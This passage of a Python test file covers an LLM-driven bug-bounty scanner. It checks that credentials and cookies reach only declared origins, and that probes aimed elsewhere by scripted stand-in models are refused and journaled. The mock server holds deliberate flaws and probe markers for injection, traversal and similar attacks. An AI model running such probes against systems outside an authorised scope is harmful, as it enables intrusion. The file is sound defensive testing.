    assert back(A + "/", "s=1; Expires=Thu, 01 Jan 1970 00:00:01 GMT", "t=2") == "t=2"
    carrier = _on_a(IDENTITIES[1])
    for answer in (("s=1", "t=2"), ("s=; Max-Age=0",)):
        carrier.harvest(A + "/", _answered(A, *answer))
    assert carrier.request_headers(A + "/") == {**IDENTITIES[1], "Cookie": "t=2"}
    carrier = _on_a(IDENTITIES[0])
    carrier.harvest(A + "/", _answered(A, "s=1; Max-Age=60"))
    assert carrier.request_headers(A + "/") == {"Cookie": f"{COOKIE}; s=1"}
    now[0] += 61
    assert carrier.request_headers(A + "/") == {"Cookie": COOKIE}


def test_i1074_a_url_without_a_key_stores_and_adds_nothing() -> None:
    carrier = _on_a(IDENTITIES[0])
    for url in ("https://a.h.test:8443\t/", "ftp://a.h.test/", "not a url", ""):
        carrier.harvest(url, _answered(url, "s=1; Path=/"))
        assert carrier._jars == {} and carrier.request_headers(url) is None
    carrier.harvest(A + "/", _answered(A, "s=1; Path=/"))
    assert carrier.request_headers("https://a.h.test:8443\t/") is None


def test_i1074_a_non_ascii_cookie_is_dropped_alone(tmp_path: Path) -> None:
    """httpx refuses to send it: kept, it would make every later request to A raise."""
    ctx = _ctx(tmp_path)
    for bad in ("bad=\u00e9; Path=/".encode(), b"bad=\xe9; Path=/"):
        for eye in EYES:
            net = Net()
            net.emit(A, bad, "ok=1; Path=/")
            with net.client() as http:
                eyes = model_hunt_eyes(http, HttpProbe(http), _on_a(IDENTITIES[0]))
                for _ in range(2):
                    assert _look(eyes, eye, A + "/", http, ctx).facts["status"] == 200
            assert net.cookies() == [COOKIE, f"{COOKIE}; ok=1"]


def test_i1074_a_url_httpx_refuses_fails_as_without_isolation(tmp_path: Path) -> None:
    ctx = _ctx(tmp_path)

    def refused(carrier: IdentityCarrier, eye: str, url: str) -> tuple[object, ...]:
        """The exception, the requests counted and the journal, on an origin that has a jar."""
        net = Net()
        net.emit(A, "s=1; Path=/")
        journal: list[tuple[str, object]] = []
        with net.client() as http:
            eyes = model_hunt_eyes(http, HttpProbe(http), carrier)
            _look(eyes, eye, A + "/", http, ctx)
            http._guard.audit = SimpleNamespace(
                refused=lambda **kw: journal.append(("refused", kw["reason"])),
                before_send=lambda **kw: journal.append(("send", kw["url"] == url)),
                after_send=lambda _seq, **kw: journal.append(("after", kw["error"])))
            with pytest.raises(Exception) as caught:  # noqa: B017, PT011 - compared below
                _look(eyes, eye, url, http, ctx)
            assert len(net.seen) == 1  # nothing left for the refused URL
            return type(caught.value), str(caught.value), http.sent_count, journal

    for url, error in ((f"{A}/{'a' * 70_000}", httpx.InvalidURL),
                       (f"{A}/\ud800", ScopeViolation)):
        carrier = _on_a(IDENTITIES[0])
        carrier.harvest(A + "/", _answered(A, "s=1; Path=/"))
        assert carrier.request_headers(url) == carrier.headers_for(url) == IDENTITIES[0]
        for eye in ("GET", "PROBE"):
            with_it, without = (refused(c, eye, url) for c in (carrier, NO_IDENTITY))
            assert with_it == without, (error, eye)
            assert with_it[0] is error


class _Script:
    """Deterministic stand-in LLM: plays ``calls`` in order, then finishes."""

    def __init__(self, calls: list[dict[str, object]]) -> None:
        self._left = [*calls, {"tool": "final", "args": {}}]

    def complete(self, req: CompletionRequest) -> CompletionResult:
        del req
        return CompletionResult(
            text=json.dumps({"thought": "t", "action": self._left.pop(0)}),
            prompt_tokens=5, completion_tokens=5, finish_reason="stop", tool_calls=None)


def test_i1067_cli_the_session_lives_on_a_and_never_reaches_b(
        turning: TurningSite, site: Any, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    b = site()  # in scope, not declared, same host, other port
    target = _workspace(tmp_path, monkeypatch, turning, {"opA": [turning.origin + "/"]})
    config.scope_path(target).write_text(json.dumps(
        {"assets": [turning.origin + "/", b.origin + "/"], "exclusions": []}), "utf-8")
    calls: list[dict[str, object]] = []
    for origin in (turning.origin, b.origin, turning.origin):
        calls += [
            {"tool": "http_fetch", "args": {"url": origin + "/account"}},
            {"tool": "http_probe", "args": {"url": origin + "/account"}},
            {"tool": "http_fetch", "args": {"url": origin + "/account", "method": "POST",
                                            "content_type": "form", "body": {"q": "x"}}}]
    monkeypatch.setattr(cli, "make_provider", lambda card: _Script(calls))
    hunt = ["--model", CARD, "hunt", target, "--goal", "look", "--max-steps", "12"]

    assert cli.main(hunt) == 0  # witness, without --as: A's cookie does reach B
    assert [a["cookie"] for a in b.asked] == ["trace=T"] * 3
    assert turning.statuses == [401] * 6
    b.asked.clear()
    turning.asked.clear()
    turning.statuses.clear()

    assert cli.main([*hunt, "--as", "opA"]) == 0
    assert [a["cookie"] for a in b.asked] == [None] * 3
    assert turning.statuses == [200] * 6
    assert [a["cookie"] for a in turning.asked][1:] == [
        f"__Host-test=turned-{n}-DO-NOT-LEAK; trace=T" for n in range(1, 6)]
    # I1073: outside the raw artefacts, no file of the run holds a value, given or harvested
    files = [p for p in (tmp_path / "state").rglob("*") if p.is_file()]
    kept = [p for p in files if "raw" not in p.parts and p.name != "accounts.json"]
    assert any("http_fetch" in p.read_text("utf-8", "replace") for p in kept)  # the trajectory
    assert [p for p in kept if "DO-NOT-LEAK" in p.read_text("utf-8", "replace")] == []


# === I1075-I1087 the single gate: every identity-bearing request (PLAN §BH73.13) ==============

_CLAIMS: Final = "eyJzdWIiOiJvcEEtRE8tTk9ULUxFQUsifQ"  # what every token derived from the JWT keeps
_JWT: Final = f"eyJhbGciOiJIUzI1NiJ9.{_CLAIMS}.c2lnbmF0dXJl"
_NEEDLES: Final = (SECRET, _CLAIMS)
WHOLE: Final = {"Authorization": f"Bearer {_JWT}", "Cookie": f"sid={SECRET}", "X-Id": SECRET}
FLAGS: Final = {f"include_{family}": True for family in (
    "cmdi", "xss", "sqli", "ssti", "open_redirect", "cors", "path_traversal", "nosqli", "jwt",
    "csrf")}
WITHHELD: Final = ("this identity is not declared for this origin in accounts.json "
                   "'model_hunt_identities'; request not sent")
_ONE: Final[dict[str, object]] = {"param": "q", "identity": "opA"}
# tool -> (path, its other args, the fact that says it found something)
PROBES: Final[dict[str, tuple[str, dict[str, object], str]]] = {
    "idor_probe": ("/o/{id}", {"id_self": 1, "id_other": 2, "identity_self": "opA",
                               "identity_other": "opB"}, "cross_user_access"),
    "cmdi_probe": ("/ping", _ONE, "executed"),
    "xss_probe": ("/echo", _ONE, "reflected_unescaped"),
    "sqli_probe": ("/sql", _ONE, "confirmed"),
    "ssti_probe": ("/greet", _ONE, "evaluated"),
    "open_redirect_probe": ("/go", _ONE, "redirected_offsite"),
    "cors_probe": ("/api", {"identity": "opA"}, "reflected_with_credentials"),
    "path_traversal_probe": ("/read", {**_ONE, "known_file": "/robots.txt"}, "traversed"),
    "nosqli_probe": ("/users", _ONE, "confirmed"),
    "jwt_probe": ("/me", {"identity": "opA"}, "accepted"),
    "csrf_probe": ("/change", {"identity": "opA", "fields": {"pw": "new"}, "success": "Changed",
                               "restore": {"pw": "old"}}, "confirmed"),
}


class Shop(Net):
    """``Net`` whose every path has the flaw its probe looks for, on every origin."""

    def _answer(self, request: httpx.Request) -> httpx.Response:
        sets = [("set-cookie", v) for v in super()._answer(request).headers.get_list("set-cookie")]
        status, body, headers = self._page(request)
        return httpx.Response(status, content=body.encode(), headers=[*headers, *sets])

    def _page(self, request: httpx.Request) -> tuple[int, str, list[tuple[str, str]]]:
        path, asked = request.url.path, request.url.params
        q = asked.get("q", "")
        html = [("content-type", "text/html")]
        if path.startswith("/o/"):
            return (200, f"object {path}", []) if "x-id" in request.headers else (401, "", [])
        if path == "/ping":
            return 200, "PING\n" + "\n".join(compute_markers(q)), []
        if path == "/sql":
            broken = "You have an error in your SQL syntax; check the manual that corresponds to " \
                     "your MySQL server version" if "'" in q else "one row"
            return 200, broken, []
        if path == "/greet":
            return 200, "Hello " + " ".join(evaluate_template(q)), html
        if path == "/go":
            return 302, "", [("location", q)]
        if path == "/api" and "origin" in request.headers:
            return 200, "{}", [("access-control-allow-origin", request.headers["origin"]),
                               ("access-control-allow-credentials", "true")]
        if path == "/robots.txt" or (path == "/read" and "../" in q):
            return 200, "public robots", []
        if path == "/users":
            return 200, "a long list of rows" if "q[$ne]" in asked else "[]", []
        if path == "/me":
            return (200 if "authorization" in request.headers else 401), "", []
        if path == "/change" and "pw" in asked:
            return 200, "Changed", html
        return 200, f"<p>{q}</p>", html


def _identities() -> list[Identity]:
    return [Identity("opA", dict(WHOLE)), Identity("opB", {"X-Id": f"B-{SECRET}"})]


def _gate(http: HttpClient, *origins: str, second: tuple[str, ...] | None = None) -> IdentityGate:
    """opA and opB, both declared for ``origins`` (opB for ``second`` when given)."""
    return identity_gate({
        "identities": {i.label: i.headers for i in _identities()},
        "model_hunt_identities": {"opA": list(origins),
                                  "opB": list(origins if second is None else second)},
    }, http._guard)


def _bare() -> SessionStore:
    store = SessionStore()
    for identity in _identities():
        store.set(identity)
    return store


def _tools(http: HttpClient, sessions: SessionStore) -> dict[str, Any]:
    tools, _ = build_runtime_tools(http, sessions, **FLAGS)
    assert set(tools) == {*PROBES, "http_probe", "recon_probe"}
    return tools


def _aim(name: str, origin: str, **other: object) -> dict[str, Any]:
    path, args, _ = PROBES[name]
    where = "url_template" if name == "idor_probe" else "url"
    return {where: origin + path, **args, **other}


def _leaks(requests: list[httpx.Request]) -> list[httpx.Request]:
    """The requests in which something of an identity, or derived from it, can be read."""
    def read(r: httpx.Request) -> str:
        head = "\n".join(f"{k.decode()}: {v.decode()}" for k, v in r.headers.raw)
        return unquote(f"{r.url}\n{head}\n{r.content.decode()}")
    return [r for r in requests if any(needle in read(r) for needle in _NEEDLES)]


@pytest.mark.parametrize("name", PROBES)
def test_i1075_no_probe_sends_an_identity_to_an_undeclared_origin(
        name: str, tmp_path: Path) -> None:
    ctx = _ctx(tmp_path)
    for b in OTHERS:  # another port, another scheme, a sibling, the parent
        net = Shop()
        net.emit(A, f"sess={SECRET}; Path=/; Domain=h.test")
        with net.client() as http:
            tool = _tools(http, _gate(http, A))[name]
            tool.run(_aim(name, A), http._guard, ctx)  # A is declared: it works, and sets a cookie
            assert _leaks(net.seen), b
            net.seen.clear()
            with pytest.raises(IdentityWithheld):
                tool.run(_aim(name, b), http._guard, ctx)
            assert net.seen == [], b
            http.get(b + "/", "ACTIVE_SCANNING")
            assert net.cookies() == [None], b
        # WITNESS: the same call on a bare store does reach B with the identity
        net = Shop()
        with net.client() as http:
            _tools(http, _bare())[name].run(_aim(name, b), http._guard, ctx)
            assert _leaks(net.seen), b


def test_i1075_a_label_that_declares_nothing_goes_nowhere(tmp_path: Path) -> None:
    net = Shop()
    with net.client() as http:
        tools = _tools(http, _gate(http))
        for name in PROBES:
            with pytest.raises(IdentityWithheld):
                tools[name].run(_aim(name, A), http._guard, _ctx(tmp_path))
    assert net.seen == []


@pytest.mark.parametrize("name", PROBES)
def test_i1076_towards_a_declared_origin_nothing_changes(
        name: str, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    seeded = random.Random
    monkeypatch.setattr(random, "Random", lambda *_a: seeded(7))
    ctx, played = _ctx(tmp_path), []
    for confined in (True, False):
        net = Shop()
        with net.client() as http:
            tool = _tools(http, _gate(http, A) if confined else _bare())[name]
            res = tool.run(_aim(name, A), http._guard, ctx)
        assert tool.name == name
        assert res.facts[PROBES[name][2]] is True and res.tool == name
        played.append((
            tool.category, [(r.method, str(r.url), r.headers.raw, r.content) for r in net.seen],
            {k: v for k, v in res.facts.items() if not k.endswith("_ref")}))
    assert played[0] == played[1]
    assert _leaks(net.seen)


def test_i1076_a_mutating_probe_stays_declared_mutating(tmp_path: Path) -> None:
    played = []
    for confined in (True, False):
        net = Shop()
        with net.client() as http:
            _tools(http, _gate(http, A) if confined else _bare())["cors_probe"].run(
                _aim("cors_probe", "", url=A + "/account/delete?id=1"), http._guard, _ctx(tmp_path))
        played.append([str(r.url) for r in net.seen])
    assert played[0] == played[1] and len(played[0]) == 3


def test_i1076_the_anonymous_control_of_idor_has_no_cookie(tmp_path: Path) -> None:
    net = Shop()
    net.emit(A, "sess=ROT; Path=/")
    with net.client() as http:
        res = _tools(http, _gate(http, A))["idor_probe"].run(
            _aim("idor_probe", A), http._guard, _ctx(tmp_path))
    assert res.facts["cross_user_access"] is True
    assert net.cookies() == [f"sid={SECRET}", f"sid={SECRET}", None, None]
    assert "x-id" not in net.seen[-1].headers


def test_i1077_each_request_is_judged(tmp_path: Path) -> None:
    ctx, b = _ctx(tmp_path), "https://b.h.test:8443"

    def withheld(name: str, args: dict[str, Any], *origins: str,
                 second: tuple[str, ...] | None = None) -> list[str]:
        net = Shop()
        with net.client() as http, pytest.raises(IdentityWithheld):
            _tools(http, _gate(http, *origins, second=second))[name].run(args, http._guard, ctx)
        return [f"{r.url.scheme}://{r.url.netloc.decode()}" for r in net.seen]

    # the host itself varies: what goes to A goes, what goes to B does not
    moving = _aim("idor_probe", "", url_template="https://{id}.h.test:8443/o/1", id_self="a",
                  id_other="b")
    assert withheld("idor_probe", moving, A) == [A]
    # two labels: only where BOTH are declared
    assert withheld("idor_probe", _aim("idor_probe", b), A, b, second=(A,)) == []
    assert withheld("idor_probe", _aim("idor_probe", b), A, second=(A, b)) == []
    # the second-order setter, then the reader
    setter = {"url": b + "/save", "param": "v"}
    assert withheld("sqli_probe", _aim("sqli_probe", A, setter=setter), A) == []
    setter = {"url": A + "/save", "param": "v"}
    assert withheld("sqli_probe", _aim("sqli_probe", b, setter=setter), A) == [A]
    # a URL that LOOKS like A: the scope refuses these two itself, and still nothing is sent
    net = Shop()
    with net.client() as http:
        for url in ("https://a.h.test:8443@b.h.test:8443/me", A + "\t/me"):
            with pytest.raises(ScopeViolation):
                _tools(http, _gate(http, A))["jwt_probe"].run(
                    _aim("jwt_probe", "", url=url), http._guard, ctx)
    assert net.seen == []


def test_i1078_nothing_is_lent_outside_a_run(tmp_path: Path) -> None:
    net, ctx = Shop(), _ctx(tmp_path)
    with net.client() as http:
        gate = _gate(http, A)
        texts = set()
        for label in ("opA", "ghost"):
            with pytest.raises(KeyError) as err:
                gate.get(label)
            texts.add(str(err.value))
        assert len(texts) == 1 and "opA" not in texts.pop()
        with pytest.raises(KeyError):  # a probe nobody confined
            IdorProbe(http, gate).run(_aim("idor_probe", A), http._guard, ctx)
        with pytest.raises(KeyError, match="unknown identity label: 'ghost'"):
            _tools(http, gate)["cors_probe"].run(
                _aim("cors_probe", A, identity="ghost"), http._guard, ctx)
        gate.set(Identity("opA", dict(WHOLE)))  # no origin given: the declaration is gone
        with pytest.raises(IdentityWithheld):
            _tools(http, gate)["cors_probe"].run(_aim("cors_probe", A), http._guard, ctx)
    assert net.seen == []


def test_i1078_no_lease_outlives_its_run_nor_reaches_another(tmp_path: Path) -> None:
    ctx, b = _ctx(tmp_path), "https://b.h.test"
    net = Shop()
    with net.client() as http:
        cors = _tools(http, _gate(http, A))["cors_probe"]
        anonymous = _aim("cors_probe", b, identity=None)
        cors.run(_aim("cors_probe", A), http._guard, ctx)
        cors.run(anonymous, http._guard, ctx)  # after a run that was lent an identity
        with pytest.raises(IdentityWithheld):
            cors.run(_aim("cors_probe", b), http._guard, ctx)
        cors.run(anonymous, http._guard, ctx)  # after a refused one
        assert [r.url.host for r in net.seen] == ["a.h.test"] * 3 + ["b.h.test"] * 6
        # an anonymous run in the middle of an identified one
        net.seen.clear()
        answer, nested = net._answer, []

        def answer_and_run(request: httpx.Request) -> httpx.Response:
            if not nested:
                nested.append(1)
                cors.run(anonymous, http._guard, ctx)
            return answer(request)

        net.transport.handler = answer_and_run
        cors.run(_aim("cors_probe", A), http._guard, ctx)
    assert sorted(r.url.host for r in net.seen) == ["a.h.test"] * 3 + ["b.h.test"] * 3
    assert all(r.url.host == "a.h.test" for r in _leaks(net.seen))


def test_i1078_a_confined_probe_has_three_names_of_the_client(tmp_path: Path) -> None:
    net, held = Shop(), []

    class Greedy(CorsProbe):
        def __init__(self, http: HttpClient, sessions: SessionStore) -> None:
            super().__init__(http, sessions)
            held.append(http)

    with net.client() as http:
        _gate(http, A).confine(Greedy, http)
        (lent,) = held
        assert {n for n in dir(lent) if not n.startswith("_")} == {
            "request", "get", "quarantine_exempt"}
        for name in ("_client", "close", "sent_count", "send", "stream"):
            with pytest.raises(AttributeError):
                getattr(lent, name)


def test_i1078_a_replay_with_the_gate_sends_nothing(tmp_path: Path) -> None:
    net, ctx = Shop(), _ctx(tmp_path)
    with net.client() as http:
        proof = _tools(http, _bare())["idor_probe"].run(
            _aim("idor_probe", A), http._guard, ctx).replay
        net.seen.clear()
        out = replay_proof(proof, http, http._guard, ctx, sessions=_gate(http, A))
        assert (out.status, out.reason) == ("inconclusive", "identity_unavailable")
        assert net.seen == []


def test_i1079_the_refusal_is_exact_and_journaled(tmp_path: Path) -> None:
    ours, other = f"https://{journaled.HOST}", f"https://b.{journaled.HOST}"
    journal = journaled.opened(tmp_path)
    guard = journaled.a_guard(tmp_path, audit=journal)
    net, ctx = Shop(), _ctx(tmp_path)
    with HttpClient(guard, client=httpx.Client(transport=net.transport)) as http:
        cors = _tools(http, _gate(http, ours))["cors_probe"]

        def refused(url: str) -> ScopeViolation:
            with pytest.raises(ScopeViolation) as err:
                cors.run(_aim("cors_probe", "", url=url), guard, ctx)
            return err.value

        first = refused(other + f"/api?t={SECRET}")
        assert type(first) is IdentityWithheld
        assert first.decision == Decision(False, "IDENTITY_NOT_DECLARED", WITHHELD)
        assert guard.is_halt(first.decision) is False
        # every other refusal keeps its own words
        for url, reason in (("https://out.test/", "OUT_OF_SCOPE"), ("not a url", "BAD_URL"),
                            (f"https://secret.{journaled.HOST}/", "EXCLUDED")):
            exc = refused(url)
            assert (type(exc), exc.decision.reason) == (ScopeViolation, reason)
        flag = journaled.kill(tmp_path)
        flag.parent.mkdir(parents=True, exist_ok=True)
        flag.touch()
        with pytest.raises(Halt):
            cors.run(_aim("cors_probe", other), guard, ctx)
    assert net.seen == []
    rows = [r for r in journaled.records(journal.path) if r["kind"] == "request"]
    assert [(r["phase"], r["reason"]) for r in rows] == [
        ("refused", "IDENTITY_NOT_DECLARED"), ("refused", "OUT_OF_SCOPE"),
        ("refused", "BAD_URL"), ("refused", "EXCLUDED"), ("halted", "KILL_SWITCH")]
    assert (rows[0]["method"], rows[0]["mutating"]) == ("GET", True)
    assert SECRET not in journal.path.read_text("utf-8")


def test_i1079_the_client_that_refuses_is_shown_nothing(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    net, asked = Shop(), []
    with net.client() as http:
        real = http.request

        def spy(*args: Any, **kw: Any) -> Any:
            asked.append((args[:2], kw))
            return real(*args, **kw)

        tools = _tools(http, _gate(http, A))
        monkeypatch.setattr(http, "request", spy)
        with pytest.raises(ScopeViolation):
            tools["cors_probe"].run(
                _aim("cors_probe", "https://out.test"), http._guard, _ctx(tmp_path))
    assert asked == [(("GET", "https://out.test/api"), {"mutating": True})] and net.seen == []


def test_i1079_a_refusal_uses_no_rate(tmp_path: Path) -> None:
    net = Shop()
    policy = ExecutionPolicy(required_user_agent="t/1.0", requests_per_second=1)
    guard = ScopeGuard([detect_scope_asset(o + "/") for o in (A, OTHERS[0])], policy)

    def no_sleep(_seconds: float) -> None:
        raise AssertionError("the rate was used")

    with HttpClient(guard, client=httpx.Client(transport=net.transport), sleep=no_sleep) as http:
        cors = _tools(http, _gate(http, A))["cors_probe"]
        for _ in range(20):
            with pytest.raises(IdentityWithheld):
                cors.run(_aim("cors_probe", OTHERS[0]), guard, _ctx(tmp_path))
        http.get(A + "/", "ACTIVE_SCANNING")
    assert len(net.seen) == 1


# --- the same gate, from the command line and the MCP server ----------------------------------


class _Turned:
    """Deterministic stand-in LLM, stateless: in each task, ``calls`` in order, then the end."""

    def __init__(self, *calls: tuple[str, dict[str, Any]]) -> None:
        self._calls = calls

    def complete(self, req: CompletionRequest) -> CompletionResult:
        n = sum(m.role == "user" and m.content.startswith("OBSERVATION:") for m in req.messages)
        tool, args = self._calls[n] if n < len(self._calls) else ("final", {})
        return CompletionResult(
            text=json.dumps({"thought": "t", "action": {"tool": tool, "args": args}}),
            prompt_tokens=5, completion_tokens=5, finish_reason="stop", tool_calls=None)


B: Final = "https://b.h.test"


def _shop_cli(tmp_path: Path, mp: pytest.MonkeyPatch, net: Net, brain: object,
              **accounts: object) -> Path:
    """The workspace of target ``a.h.test``: A and B in scope, opA declared on A, opB on B."""
    mp.setenv("BUGHUNTER_STATE_DIR", str(tmp_path / "state"))
    mp.setattr(cli, "make_provider", lambda card: brain)
    mp.setattr(cli, "make_counter", lambda card, provider=None: _Counter())
    mp.setattr(cli, "HttpClient", lambda guard, **_kw: HttpClient(
        guard, client=httpx.Client(transport=net.transport)))
    folder = config.target_dir("a.h.test")
    folder.mkdir(parents=True, exist_ok=True)
    config.scope_path("a.h.test").write_text(
        json.dumps({"assets": [A + "/", B + "/"], "exclusions": []}), "utf-8")
    (folder / "accounts.json").write_text(json.dumps({
        "identities": {i.label: i.headers for i in _identities()},
        "model_hunt_identities": {"opA": [A], "opB": [B]}, **accounts}), "utf-8")
    return folder


def _rows(path: Path) -> list[dict[str, Any]]:
    return [json.loads(x) for x in path.read_text("utf-8").splitlines()] if path.exists() else []


_POINT: Final = {"identity": "opA", "points": [{"endpoint": "/ping", "param": "q",
                                                "method": "GET"}]}


@pytest.mark.parametrize("opted", [(), ("--as", "opA")], ids=["plain", "as"])
def test_i1075_cli_a_vertical_the_model_turns_elsewhere(
        opted: tuple[str, ...], tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    hunt = ["--model", CARD, "hunt", "a.h.test", *opted]
    for n, turned in enumerate((
            _aim("cmdi_probe", B),                    # the right label, another URL
            _aim("cmdi_probe", A, identity="opB"))):  # the right URL, another label
        net = Shop()
        folder = _shop_cli(tmp_path / str(n), monkeypatch, net, _Turned(("cmdi_probe", turned)),
                           cmdi=_POINT)
        assert cli.main(hunt) == 0
        assert net.seen == []
        # I1079: refused, so not tested, and nothing concluded
        steps = _rows(folder / "trajectories.jsonl")
        assert [s["outcome"] for s in steps if s["action"]["tool"] == "cmdi_probe"] == [
            "scope_denied"]
        assert steps[0]["observation_summary"] == (
            f"scope denied [IDENTITY_NOT_DECLARED]: {WITHHELD}")
        assert all("cmdi" not in e["tested_for"] for e in _rows(folder / "endpoints.jsonl"))
        assert _rows(folder / "findings.jsonl") == _rows(folder / "hypotheses.jsonl") == []
    # the model does as it is told: the vertical works, on A alone
    net = Shop()
    folder = _shop_cli(tmp_path / "ok", monkeypatch, net,
                       _Turned(("cmdi_probe", _aim("cmdi_probe", A))), cmdi=_POINT)
    assert cli.main(hunt) == 0
    assert {r.url.host for r in net.seen} == {"a.h.test"} and _leaks(net.seen)
    assert [f["status"] for f in _rows(folder / "findings.jsonl")] == ["draft"]


@pytest.mark.parametrize("opted", [(), ("--as", "opA")], ids=["plain", "as"])
def test_i1083_cli_the_free_hunt_runs_what_it_advertises(
        opted: tuple[str, ...], tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    net, served = Shop(), []
    calls = [("idor_probe", _aim("idor_probe", A)), ("idor_probe", _aim("idor_probe", B)),
             ("recon_probe", {"base": A})]
    folder = _shop_cli(tmp_path, monkeypatch, net, _Turned(*calls))
    real = cli.run_react

    def spy(*args: Any, **kw: Any) -> Any:
        served.append((set(kw["tools"]), {s.name for s in kw["tool_specs"]}))
        return real(*args, **kw)

    monkeypatch.setattr(cli, "run_react", spy)
    assert cli.main(["--model", CARD, "hunt", "a.h.test", "--goal", "look", "--max-steps", "6",
                     *opted]) == 0
    assert served == [({s.name for s in hunter_tool_specs()},) * 2]
    assert [s["outcome"] for s in _rows(folder / "trajectories.jsonl")][:3] == ["unknown_tool"] * 3
    assert net.seen == []


def _mcp(net: Net, brain: object | None = None, target: str = "a.h.test") -> McpRuntime:
    scope = parse_scope(config.scope_path(target).read_text("utf-8"))
    return McpRuntime(
        target=target, scope=scope, guard=ScopeGuard(scope.assets, config.build_policy(scope)),
        card=None if brain is None else load_model_card(_REPO / CARD), enable_mutation=True,
        http_factory=lambda g: HttpClient(g, client=httpx.Client(transport=net.transport)),
        provider_factory=lambda card: brain,  # type: ignore[arg-type,return-value]
        counter_factory=lambda card, provider: _Counter())


def _tool(runtime: McpRuntime, name: str, args: dict[str, Any]) -> tuple[bool, str]:
    answer = McpServer(runtime).handle({"jsonrpc": "2.0", "id": 1, "method": "tools/call",
                                        "params": {"name": name, "arguments": args}})
    assert answer is not None
    return answer["result"]["isError"], answer["result"]["content"][0]["text"]


def test_i1083_mcp_the_hunt_runs_what_it_advertises(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    net, served = Shop(), []
    folder = _shop_cli(tmp_path, monkeypatch, net, None)
    real = mcp_runtime.run_react

    def spy(*args: Any, **kw: Any) -> Any:
        served.append((set(kw["tools"]), {s.name for s in kw["tool_specs"]}))
        return real(*args, **kw)

    monkeypatch.setattr(mcp_runtime, "run_react", spy)
    brain = _Turned(("idor_probe", _aim("idor_probe", A)), ("recon_probe", {"base": A}))
    with _mcp(net, brain) as runtime:
        assert runtime.run_hunt({"goal": "look", "max_steps": 4}).is_error is False
    assert served == [({s.name for s in tool_specs()},) * 2]
    assert [s["outcome"] for s in _rows(folder / "trajectories.jsonl")][:2] == ["unknown_tool"] * 2
    assert net.seen == []


def test_i1075_mcp_the_direct_probe_is_confined(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    net = Shop()
    _shop_cli(tmp_path, monkeypatch, net, None,
              model_hunt_identities={"opA": [A], "opB": [A]})
    with _mcp(net) as runtime:
        error, text = _tool(runtime, "idor_probe", _aim("idor_probe", B))
        assert error and "IDENTITY_NOT_DECLARED" in text and SECRET not in text
        assert net.seen == []
        error, text = _tool(runtime, "idor_probe", _aim("idor_probe", A))
        assert not error and len(net.seen) == 4 and _leaks(net.seen)


def test_i1080_an_identity_that_was_not_sent_retracts_nothing(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
        capsys: pytest.CaptureFixture[str]) -> None:
    """BH77 (PLAN §BH77.6): an undeclared identity marks its draft, and no longer stops
    ``validate``. The stop itself, for a probe the model turned elsewhere, is guarded by I1108."""
    monkeypatch.setenv("BUGHUNTER_STATE_DIR", str(tmp_path / "state"))
    idor_cli._wire(monkeypatch)
    idor_cli._write_scope_and_accounts()
    target = idor_cli.TARGET
    folder = config.target_dir(target)
    assert cli.main(["--model", CARD, "hunt", target]) == 0
    before = (folder / "findings.jsonl").read_bytes()
    assert [f["status"] for f in _rows(folder / "findings.jsonl")] == ["draft"]
    declared = json.loads((folder / "accounts.json").read_text("utf-8"))
    (folder / "accounts.json").write_text(
        json.dumps({k: v for k, v in declared.items() if k != "model_hunt_identities"}), "utf-8")
    capsys.readouterr()

    def marked(rows: int) -> None:
        after = (folder / "findings.jsonl").read_bytes()
        assert after.startswith(before) and after.count(b"\n") == rows
        last = _rows(folder / "findings.jsonl")[-1]
        assert (last["status"], last["validator"]["verdict"]) == (
            "draft", "INCONCLUSIVE:identity_withheld")

    assert cli.main(["--model", CARD, "validate", target]) == 0
    said = capsys.readouterr()
    assert "-> INCONCLUSIVE:identity_withheld (status=draft)" in said.out
    assert "validate aborted" not in said.err
    marked(2)

    net = Net()
    net.transport = idor_cli._mock_shop()
    with _mcp(net, idor_cli._Brain(), target) as runtime:
        error, text = _tool(runtime, "validate", {})
    assert not error and "-> INCONCLUSIVE:identity_withheld (status=draft)" in text
    marked(3)

    def broken(*_args: Any, **_kw: Any) -> Any:
        raise OSError("disk full")

    with monkeypatch.context() as mp, _mcp(net, idor_cli._Brain(), target) as runtime:
        mp.setattr(mcp_runtime, "run_validate", broken)  # a real error is not such a stop
        with pytest.raises(OSError, match="disk full"):
            runtime.run_validate({})

    (folder / "accounts.json").write_text(json.dumps(declared), "utf-8")
    assert cli.main(["--model", CARD, "validate", target]) == 0
    assert _rows(folder / "findings.jsonl")[-1]["status"] == "validated"


# --- the cookies of the shared client ---------------------------------------------------------


@pytest.mark.parametrize("trusted", [False, True])
def test_i1081_lending_an_identity_empties_and_closes_every_jar(
        trusted: bool, tmp_path: Path) -> None:
    net = Shop()
    for origin in (A, B):
        net.emit(origin, "sess=ROT; Path=/; Domain=h.test")
    with net.client(trusted=trusted) as http:
        for origin in (A, B):  # each client of a ``_ByOrigin`` now holds a cookie
            http.get(origin + "/", "ACTIVE_SCANNING")
        http.get(A + "/", "ACTIVE_SCANNING")
        assert net.cookies()[-1] == "sess=ROT"  # WITNESS
        cors = _tools(http, _gate(http, A))["cors_probe"]
        cors.run(_aim("cors_probe", A), http._guard, _ctx(tmp_path))
        net.seen.clear()
        for origin in (A, B, A, B):
            http.get(origin + "/", "ACTIVE_SCANNING")
    assert net.cookies() == [None] * 4


def test_i1081_a_command_that_lends_nothing_keeps_its_cookies(tmp_path: Path) -> None:
    ctx, played = _ctx(tmp_path), []
    for confined in (True, False):
        net = Shop()
        net.emit(A, "sess=ROT; Path=/; Domain=h.test")
        with net.client() as http:
            tools = _tools(http, _gate(http, A) if confined else _bare())
            for origin in (A, B):
                tools["cors_probe"].run(
                    _aim("cors_probe", origin, identity=None), http._guard, ctx)
        played.append(net.cookies())
    assert played[0] == played[1] == [None] + ["sess=ROT"] * 5


class LoginShop(Shop):
    def _page(self, request: httpx.Request) -> tuple[int, str, list[tuple[str, str]]]:
        if request.url.path == "/rest/user/login":
            return 200, json.dumps({"authentication": {"token": _JWT, "bid": 1}}), []
        if request.url.path.startswith("/o/"):
            found = "authorization" in request.headers
            return (200, f"object {request.url.path}", []) if found else (401, "", [])
        return super()._page(request)


def test_i1081_i1082_auth_login_is_usable_on_its_base_alone(
